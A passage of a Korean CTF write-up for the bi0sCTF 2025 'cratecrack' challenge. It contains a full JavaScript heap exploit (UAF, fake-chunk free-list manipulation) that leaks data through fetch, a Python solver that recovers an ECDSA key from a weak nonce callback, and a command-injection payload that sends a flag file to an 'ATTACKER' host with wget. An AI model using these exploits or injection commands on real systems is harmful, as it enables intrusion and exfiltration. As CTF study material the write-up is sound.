guard가 없다면 `b`는 top chunk와 인접하므로 해제 시 free-list에 들어가지 않고 top chunk와 병합된다. 따라서 `b`의 payload에 free-list 포인터(`FWD`, `BKD`)가 남지 않는다.

반면 guard chunk가 있으면 `a`, `b` 모두 top chunk와 인접하지 않으므로 두 chunk 모두 free-list에 추가된다.

이제 앞의 두 chunk를 순서대로 해제한다.

```javascript
const a = add(JUNK);
const b = add(JUNK);
add(JUNK); // guard

del(a);
del(b);
```

`tree()`는 해제된 chunk를 free-list의 맨 앞에 삽입하므로 다음과 같은 상태가 된다.

```text
b -> a
```

이때 `b.FWD`는 `a`를 가리킨다.

두 chunk의 크기는 모두 0x20 이므로 `a + 0x20`은 다음 chunk인 `b`의 payload 시작점과 일치한다.

```text
a + 0x20 = b
```

따라서 `getId(a)`는 `b`의 첫 qword인 `b.FWD`를 읽으며, 그 값으로 `a`의 주소가 릭된다.

```text
getId(a) = b.FWD = a
```

릭한 주소에서 고정된 offset을 빼면 heap base를 구할 수 있다.

```text
heap = getId(a) - 0x40
```

이후 free-list에 남아 있는 두 chunk를 다시 할당해 비운다.

```javascript
add(JUNK);
add(JUNK);
```

그다음 작은 note 두 개를 연속으로 할당하고 각각 `note1`, `note2`라고 한다.

```javascript
let note1 = add(JUNK);
let note2 = add(JUNK);
```

이 상태에서 `trigger_encryption()`을 호출하면 heap은 다음과 같이 배치된다.

```text
heap + 0x0a0 : note1
heap + 0x0c0 : note2
heap + 0x0e0 : signature 1
heap + 0x130 : signature 2
heap + 0x180 : ciphertext
heap + 0x1b0 : public key
```

`note2`는 `0x20` 크기의 chunk이므로 `getId(note2)`는 바로 뒤에 있는 첫 번째 서명(signature 1)의 첫 qword를 읽을 수 있다. 

```text
note2 + 0x20 = signature 1
```

### Fake chunk traversal

앞에서는 `note2`를 이용해 첫 번째 서명의 첫 qword만 leak했다. 하지만 필요한 데이터는 두 서명과 암호문 전체다.

`getId()`는 항상 전달된 note pointer에서 `0x20`바이트 뒤의 qword만 읽는다. 따라서 note pointer 자체를 8바이트씩 이동시키면 읽는 위치도 함께 8바이트씩 이동한다.

이를 위해 free-list를 조작하여 allocator가 공격자가 구성한 fake chunk를 새로운 note로 반환하도록 만든다.

먼저 `note2`의 payload에 fake chunk metadata를 구성하고, UAF를 이용해 해제된 `note1`의 `FWD`가 해당 fake chunk를 가리키도록 변조한다.

```text
note1.FWD = next_fake

next_fake - 0x08 : 0x20
next_fake + 0x00 : 0
next_fake + 0x08 : note1
```

`next_fake - 0x08`에는 fake chunk의 size field인 `0x20`을 기록한다.

`next_fake + 0x00`과 `next_fake + 0x08`에는 각각 `FWD`와 `BKD`를 배치한다. allocator가 fake chunk를 unlink할 수 있도록 `BKD`는 `note1`을 가리키게 한다.

이후 `addNote()`를 두 번 호출하면 `note1`과 `next_fake`가 차례대로 할당된다.

새로 할당된 fake chunk에 대해 같은 과정을 반복하면 `getId()`의 읽기 위치를 매번 8바이트씩 앞으로 이동시킬 수 있다.

### [+]Writing addresses

fake chunk를 free-list에 연결하려면 `note1.FWD`, `next_fake.BKD`, chunk size와 같은 값을 note의 payload에 기록해야 한다. 이러한 64비트 값은 리틀 엔디언으로 저장될 때 흔히 NUL 바이트를 포함한다.

그러나 `edit()`은 입력을 `strlen()`으로 처리하므로 첫 번째 NUL 바이트를 문자열의 끝으로 판단한다. 따라서 NUL 이후의 바이트는 한 번에 복사할 수 없다.

```c
size_t len = strlen(input);

memcpy(noteBook[idx], input, len);
noteBook[idx][len] = '\0';
```

이를 우회하기 위해 먼저 NUL 바이트를 0xff 같은 값으로 치환해 전체 데이터를 기록한 뒤, `edit()`이 복사 마지막 위치에 NUL을 추가하는 동작을 이용해 필요한 위치의 NUL을 뒤에서부터 복원한다.

```javascript
function writeExact(i, data) {
    const tmp = data.map(x => x || 0xff);
    edit(i, tmp);

    for (let z = data.length - 1; z >= 0; z--) {
        if (data[z] !== 0)
            continue;

        const part = tmp.slice(0, z + 1);
        part[z] = 0;
        edit(i, part);
    }
}
```

결과적으로 위 함수를 통해 fake chunk의 size와 `FWD`, `BKD` 포인터를 정확한 바이트 값으로 기록할 수 있다. 

전체 JavaScript exploit은 다음과 같다.

```javascript
<script>
const JUNK = [0x4a, 0];

const add  = a => aespa.secure_addNote(a);
const del  = i => aespa.secure_deleteNote(i);
const edit = (i, a) => aespa.secure_edit(a.concat(0), i);
const read = i => BigInt(aespa.secure_getId(i));

function p64(x) {
    const out = [];

    for (let i = 0; i < 8; i++, x >>= 8n)
        out.push(Number(x & 0xffn));

    return out;
}

function writeExact(i, data) {
    const tmp = data.map(x => x || 0xff);
    edit(i, tmp);

    for (let z = data.length - 1; z >= 0; z--) {
        if (data[z] !== 0)
            continue;

        const part = tmp.slice(0, z + 1);
        part[z] = 0;
        edit(i, part);
    }
}

const a = add(JUNK);
const b = add(JUNK);
add(JUNK);                    // guard

del(a);
del(b);

const heap = read(a) - 0x40n;

add(JUNK);
add(JUNK);                    // free-list 비우기

let note1 = add(JUNK);
let note2 = add(JUNK);

const note1Addr = heap + 0xa0n;
const secrets   = heap + 0xe0n;
const head      = heap + 0x10n;

aespa.secure_encryption();

const words = [read(note2)];

for (let off = 8n; off < 0xc0n; off += 8n) {
    del(note1);

    writeExact(
        note1,
        p64(secrets - 0x20n + off).concat(p64(head))
    );

    writeExact(
        note2,
        p64(0x20n).concat(p64(0n), p64(note1Addr))
    );

    note1 = add(JUNK);
    note2 = add(JUNK);

    words.push(read(note2));
    del(note2);
}

fetch("/?d=" + words.map(x => x.toString(16)).join("."));
</script>
```
### Parsing leak

이렇게 leak한 데이터는 단순한 qword들의 나열이다. 따라서 이 내용을 하나의 byte array로 복원한 뒤, heap 배치에 따라 두 서명과 암호문을 분리해줘야한다. 

```python
raw = b"".join(
    int(x, 16).to_bytes(8, "little")
    for x in leak.split(".")
)

sig1   = raw[0x00:0x40]
sig2   = raw[0x50:0x90]
cipher = raw[0xa0:0xc0]
```

또 한 가지, heap에 저장되어 있는 서명은 `signature = r || s` 식으로 직렬화된 ECDSA 서명이 아니고  `secp256k1_ecdsa_signature` 구조체 자체이다.  

따라서 우리가 leak한 데이터는 라이브러리 내부 표현이며, x86_64에서는 각 32바이트 scalar가 little-endian으로 저장되어 있다. 이를 일반적인 compact signature(`r || s`) 형식으로 변환하기 위해 각 scalar의 byte order를 뒤집어줘야 한다. 

```python 
sig1 = sig1[:32][::-1] + sig1[32:][::-1]
sig2 = sig2[:32][::-1] + sig2[32:][::-1]
```

### ECDSA private key 복구

앞에서 leak한 두 서명은 같은 개인키로 생성되었다. 

사실 일반적인 ECDSA라면 서명마다 예측 불가능한 nonce를 사용하므로, 서명만으로 개인키를 복구할 수 없다. 

하지만 이 문제는 nonce를 생성하는 과정을 직접 구현하면서 취약한 callback을 사용한다.

기존에 `trigger_encryption()`에서 ECDSA 서명을 생성하는 부분은 다음과 같다.

```c
secp256k1_ecdsa_sign(
    context,
    signature,
    message_hash,
    private_key,
    nonce_callback,
    NULL
);
```

`libsecp256k1`의 `secp256k1_ecdsa_sign()`은 다섯 번째 인자로 nonce 생성 callback을 받을 수 있다. callback이 `NULL`이면 라이브러리의 기본 nonce 생성 함수를 사용하고, 함수 포인터가 전달되면 해당 callback을 호출해 서명에 사용할 nonce를 생성한다.

```c
int secp256k1_ecdsa_sign(
    const secp256k1_context *context,
    secp256k1_ecdsa_signature *signature,
    const uint8_t message_hash[32],
    const uint8_t private_key[32],
    nonce_function nonce_callback,
    const void *nonce_data
);
```

동작을 단순화하면 다음과 같다.

```c
int secp256k1_ecdsa_sign(
    context,
    signature,
    const uint8_t message_hash[32],
    const uint8_t private_key[32],
    nonce_function nonce_callback,
    void *nonce_data
) {
    uint8_t nonce[32];

    if (nonce_callback == NULL)
        nonce_callback = default_nonce_function;

    if (!nonce_callback(
            nonce,
            message_hash,
            private_key,
            NULL,
            nonce_data,
            0))
        return 0;

    return ecdsa_sign_with_nonce(
        signature,
        message_hash,
        private_key,
        nonce
    );
}
```

이 문제는 라이브러리의 기본 nonce 생성 함수를 사용하지 않고, 챌린지에서 직접 구현한 `sub_2E60`(libbob.so) 을 callback으로 전달한다.

`sub_2E60`의 구현은 다음과 같다.

```
movups  xmm0, [rdx]
movups  [rdi], xmm0
movups  xmm0, [rsi]
movups  [rdi+10h], xmm0
mov     eax, 1
ret
```

SysV x86-64 calling convention에서 `rdi`, `rsi`, `rdx`는 각각 nonce 출력 버퍼, message hash, private key를 가리킨다.

따라서 callback은 다음과 같이 동작한다.

```c
int nonce_callback(
    uint8_t nonce[32],
    const uint8_t message_hash[32],
    const uint8_t private_key[32],
    const uint8_t *algorithm,
    void *data,
    unsigned int attempt
) {
    memcpy(nonce,      private_key, 16);
    memcpy(nonce + 16, message_hash, 16);
    return 1;
}
```

즉 nonce는 안전한 난수나 표준적인 방식으로 생성되지 않고, 개인키와 message hash의 앞 16바이트를 단순히 이어 붙여 만들어진다.

```text
nonce
┌─────────────────────────┬────────────────────────────┐
│ private_key[0:16]       │ message_hash[0:16]         │
└─────────────────────────┴────────────────────────────┘
```

같은 개인키로 두 메시지에 서명하므로 두 nonce의 앞 16바이트는 항상 동일하다. 반면 뒤 16바이트는 두 메시지의 SHA-256 hash로부터 계산할 수 있다. 이 관계를 이용하면 nonce를 다음과 같이 표현할 수 있다.

$$  
k_i = X \cdot 2^{128} + m_i  
$$

- $X$: `private_key[0:16]`을 정수로 해석한 값
- $m_i$: 각 `message_hash[0:16]`을 정수로 해석한 값
- $k_i$: 각 서명에 사용된 nonce
    

즉 $X$만 알 수 없고, $m_1$과 $m_2$는 두 메시지로부터 계산할 수 있다.

ECDSA 서명 $(r_i,s_i)$은 다음 관계를 만족한다.

$$  
s_i \equiv k_i^{-1}(z_i+r_i d)\pmod n  
$$

양변에 $k_i$를 곱하면 다음과 같다.

$$  
s_i k_i \equiv z_i+r_i d\pmod n  
$$

- $d$: ECDSA 개인키
- $z_i$: 전체 message hash를 정수로 해석한 값
- $k_i$: 서명에 사용된 nonce
- $(r_i,s_i)$: leak한 ECDSA 서명
- $n$: secp256k1의 curve order
    

nonce 식을 대입하면 다음과 같다.

$$  
s_i(X2^{128}+m_i)\equiv z_i+r_i d\pmod n  
$$

이를 개인키 $d$에 대해 정리한다.

$$  
d\equiv  
r_i^{-1}  
\left(  
s_iX2^{128}+s_im_i-z_i  
\right)  
\pmod n  
$$

두 서명은 같은 개인키 $d$를 사용하므로, 각 서명에서 계산한 값은 서로 같아야 한다.

$$  
r_1^{-1}  
\left(  
s_1X2^{128}+s_1m_1-z_1  
\right)  
\equiv  
r_2^{-1}  
\left(  
s_2X2^{128}+s_2m_2-z_2  
\right)  
\pmod n  
$$

이 식은 미지수 $X$ 하나에 대한 일차 합동식이다. 다음과 같이 계수와 상수항을 분리할 수 있다.

$$  
A X \equiv B \pmod n  
$$

여기서

$$  
A=  
2^{128}  
\left(  
r_1^{-1}s_1-r_2^{-1}s_2  
\right)  
\pmod n  
$$

$$
B=
r_2^{-1}(s_2m_2-z_2)
-
r_1^{-1}(s_1m_1-z_1)
\pmod n
$$

따라서 $A$의 modular inverse를 이용해 $X$를 구한다.

$$  
X\equiv BA^{-1}\pmod n  
$$

복구한 $X$를 앞의 식에 다시 대입하면 전체 개인키 $d$를 계산할 수 있다.

$$  
d\equiv  
r_1^{-1}  
\left(  
s_1X2^{128}+s_1m_1-z_1  
\right)  
\pmod n  
$$

하지만 여기서 한 가지 주의할 점이 있다.

ECDSA에서는 `(r,s)`와 `(r,n-s)`가 동일한 메시지에 대한 유효한 서명이 될 수 있다. 이는 검증 과정에서 `s`의 modular inverse를 사용하며, $n-s \equiv -s \pmod n$이므로 `(r,s)`와 `(r,n-s)`가 동일한 공개키 점을 만들기 때문이다.

`libsecp256k1`은 이러한 signature malleability를 제거하기 위해 두 값 중 작은 `s`를 선택하는 lower-S normalization을 적용하며, `secp256k1_ecdsa_sign()`이 생성하는 서명은 항상 lower-S 형태다.

따라서 heap에서 leak한 `s`가 원래 ECDSA 계산에 사용된 값인지, 아니면 정규화된 `n-s`인지 알 수 없다. 복구 과정에서는 각 서명에 대해 다음 두 후보를 모두 사용해야한다. 

$$  
s_i,\quad n-s_i  
$$

두 서명에 각각 두 후보가 있으므로 총 네 가지 조합을 검사한다.

```python
for s1_candidate in (s1, N - s1):
    for s2_candidate in (s2, N - s2):
        ...
```

각 조합에서 $X$와 $d$를 계산한 뒤, 복구한 개인키로 공개키를 생성하거나 서명을 다시 검증하여 올바른 후보를 선택한다.

마지막으로 `trigger_encryption()`과 동일한 방식으로 AES key와 IV를 생성한다.

```python
private_key = d.to_bytes(32, "big")

iv = private_key[:16]
aes_key = sha256(private_key).digest()[:16]
```

이 값을 이용해 leak한 ciphertext를 AES-128-CBC로 복호화하면 플래그를 얻을 수 있다.

```python
from hashlib import sha256
from sys import argv

from Crypto.Cipher import AES

N = 0xfffffffffffffffffffffffffffffffebaaedce6af48a03bbfd25e8cd0364141
SHIFT = 1 << 128

messages = [
    b"Lord, grant me the strength to accept the things I cannot change; "
    b"Courage to change the things I can; And wisdom to know the difference.",
    b"Wherever There Is Light, There Are Always Shadows",
]

leak = argv[1]

raw = b"".join(
    int(x, 16).to_bytes(8, "little")
    for x in leak.split(".")
)

def compact(sig):
    return sig[:32][::-1] + sig[32:][::-1]

sig1 = compact(raw[0x00:0x40])
sig2 = compact(raw[0x50:0x90])
cipher = raw[0xa0:0xc0]

hashes = [sha256(m).digest() for m in messages]

z1, z2 = [
    int.from_bytes(h, "big")
    for h in hashes
]

m1, m2 = [
    int.from_bytes(h[:16], "big")
    for h in hashes
]

r1 = int.from_bytes(sig1[:32], "big")
s1 = int.from_bytes(sig1[32:], "big")
r2 = int.from_bytes(sig2[:32], "big")
s2 = int.from_bytes(sig2[32:], "big")

for a in (s1, N - s1):
    for b in (s2, N - s2):
        r1_inv = pow(r1, -1, N)
        r2_inv = pow(r2, -1, N)

        p1 = a * SHIFT * r1_inv % N
        q1 = (a * m1 - z1) * r1_inv % N

        p2 = b * SHIFT * r2_inv % N
        q2 = (b * m2 - z2) * r2_inv % N

        x = (
            (q2 - q1)
            * pow((p1 - p2) % N, -1, N)
        ) % N

        if x >= SHIFT:
            continue

        k1 = x * SHIFT + m1
        k2 = x * SHIFT + m2

        d = (a * k1 - z1) * r1_inv % N

        if d >> 128 != x:
            continue

        if (b * k2 - z2 - r2 * d) % N:
            continue

        private = d.to_bytes(32, "big")

        key = sha256(private).digest()[:16]
        iv = private[:16]

        plain = AES.new(
            key,
            AES.MODE_CBC,
            iv
        ).decrypt(cipher)

        print(plain[:-plain[-1]].decode())
```

복구한 개인키의 SHA-256 digest 앞 16바이트가 AES key로 사용되고, 개인키의 앞 16바이트가 IV로 사용된다.

따라서 개인키를 복구한 뒤 릭한 ciphertext를 AES-CBC로 복호화하고 PKCS#7 padding을 제거하면 플래그를 얻을 수 있다.

전체 익스플로잇 코드 - [solve.py](<teambi0s bi0sCTF main 2025-PWN_cratecrack/admin/exploit/solve.py>)

### Solve-2(Unintended) 

사실 언인텐 풀이는 APK를 분석하지 않아도 `script.py`의 command injection만으로 풀 수 있다 OwO ?

`ADB_Helper()`는 인자 배열을 하나의 문자열로 다시 합친 뒤 `shell=True`로 실행한다.

```python
def ADB_Helper(args):
    return subprocess.run(
        "adb {}".format(" ".join(args)),
        shell=True,
        capture_output=True
    ).stdout

ADB_Helper([
    "shell", "am", "start",
    "-n", "bi0sctf.challenge/.MainActivity",
    "--es", "url", input_url
])
```

사용자가 입력한 `input_url`은 별도의 이스케이프 없이 명령 문자열에 포함된다. 따라서 세미콜론 뒤에 임의의 shell command를 붙일 수 있다.

```sh
adb shell am start \
    -n bi0sctf.challenge/.MainActivity \
    --es url x;wget -qO- "http://ATTACKER:8000/?f=$(cat /chall/flag)"
```

중요한 점은 삽입한 명령이 Android의 `adb shell` 내부에서 실행되는 것이 아니라는 것이다.

`shell=True`로 인해 컨테이너의 shell이 세미콜론을 먼저 해석하므로 실제로는 다음 두 명령이 각각 실행된다.

```sh
adb shell am start \
    -n bi0sctf.challenge/.MainActivity \
    --es url x

wget -qO- "http://ATTACKER:8000/?f=$(cat /chall/flag)"
```

따라서 Android 내부의 `/data/data/bi0sctf.challenge/flag`가 아니라, 에뮬레이터를 실행 중인 컨테이너의 `/chall/flag`를 직접 읽을 수 있다.

참고로 출력은 `capture_output=True` 때문에 볼 수 없기 때문에,`wget` 등을 이용해 플래그를 외부 서버로 전송해야 한다. 

### Reference

- [https://blog.bi0s.in/2024/02/26/Pwn/Tallocator-bi0sctf2024/](https://blog.bi0s.in/2024/02/26/Pwn/Tallocator-bi0sctf2024/)
- [https://github.com/s41nt0l3xus/CTF-writeups/tree/master/bi0sctf-2025/cratecrack](https://github.com/s41nt0l3xus/CTF-writeups/tree/master/bi0sctf-2025/cratecrack)
